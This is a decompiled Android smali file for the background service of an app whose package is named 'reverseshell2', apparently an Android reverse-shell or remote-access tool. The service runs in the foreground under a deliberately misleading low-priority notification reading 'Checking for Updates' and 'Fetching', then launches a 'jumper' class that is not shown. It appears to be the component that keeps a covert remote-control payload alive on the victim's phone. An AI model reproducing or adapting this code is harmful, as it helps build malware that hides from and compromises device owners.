.class public Lcom/example/reverseshell2/mainService;
.super Landroid/app/Service;
.source "mainService.java"


# static fields
.field private static final CHANNEL_ID:Ljava/lang/String; = "channelid"

.field private static final NOTIFICATION_ID:I = 0x270f

.field static TAG:Ljava/lang/String; = "mainServiceClass"


# direct methods
.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 17
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    return-void
.end method

.method private createNotificationChannel()V
    .locals 3

    .line 54
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_0

    .line 55
    const-string v0, "Background service"

    const/4 v1, 0x2

    const-string v2, "channelid"

    invoke-static {v2, v0, v1}, Lcom/example/reverseshell2/functions$$ExternalSyntheticApiModelOutline0;->m(Ljava/lang/String;Ljava/lang/CharSequence;I)Landroid/app/NotificationChannel;

    move-result-object v0

    .line 57
    const-class v1, Landroid/app/NotificationManager;

    invoke-virtual {p0, v1}, Lcom/example/reverseshell2/mainService;->getSystemService(Ljava/lang/Class;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/app/NotificationManager;

    if-eqz v1, :cond_0

    .line 59
    invoke-static {v1, v0}, Lcom/example/reverseshell2/functions$$ExternalSyntheticApiModelOutline0;->m(Landroid/app/NotificationManager;Landroid/app/NotificationChannel;)V

    :cond_0
    return-void
.end method

.method public static start(Landroid/content/Context;)V
    .locals 2

    .line 24
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/example/reverseshell2/mainService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 26
    :try_start_0
    invoke-static {p0, v0}, Landroidx/core/content/ContextCompat;->startForegroundService(Landroid/content/Context;Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    return-void

    :catch_0
    move-exception p0

    .line 28
    sget-object v0, Lcom/example/reverseshell2/mainService;->TAG:Ljava/lang/String;

    const-string v1, "unable to start foreground service"

    invoke-static {v0, v1, p0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I

    return-void
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 0

    const/4 p1, 0x0

    return-object p1
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 0

    .line 40
    sget-object p1, Lcom/example/reverseshell2/mainService;->TAG:Ljava/lang/String;

    const-string p2, "in"

    invoke-static {p1, p2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 41
    invoke-direct {p0}, Lcom/example/reverseshell2/mainService;->createNotificationChannel()V

    .line 42
    new-instance p1, Landroidx/core/app/NotificationCompat$Builder;

    const-string p2, "channelid"

    invoke-direct {p1, p0, p2}, Landroidx/core/app/NotificationCompat$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    const-string p2, "Checking for Updates"

    .line 43
    invoke-virtual {p1, p2}, Landroidx/core/app/NotificationCompat$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    const-string p2, "Fetching"

    .line 44
    invoke-virtual {p1, p2}, Landroidx/core/app/NotificationCompat$Builder;->setContentText(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    sget p2, Lcom/example/reverseshell2/R$mipmap;->ic_launcher:I

    .line 45
    invoke-virtual {p1, p2}, Landroidx/core/app/NotificationCompat$Builder;->setSmallIcon(I)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    const/4 p2, -0x1

    .line 46
    invoke-virtual {p1, p2}, Landroidx/core/app/NotificationCompat$Builder;->setPriority(I)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object p1

    .line 47
    invoke-virtual {p1}, Landroidx/core/app/NotificationCompat$Builder;->build()Landroid/app/Notification;

    move-result-object p1

    const/16 p2, 0x270f

    .line 48
    invoke-virtual {p0, p2, p1}, Lcom/example/reverseshell2/mainService;->startForeground(ILandroid/app/Notification;)V

    .line 49
    new-instance p1, Lcom/example/reverseshell2/jumper;

    invoke-virtual {p0}, Lcom/example/reverseshell2/mainService;->getApplicationContext()Landroid/content/Context;

    move-result-object p2

    invoke-direct {p1, p2}, Lcom/example/reverseshell2/jumper;-><init>(Landroid/content/Context;)V

    invoke-virtual {p1}, Lcom/example/reverseshell2/jumper;->init()V

    const/4 p1, 0x1

    return p1
.end method
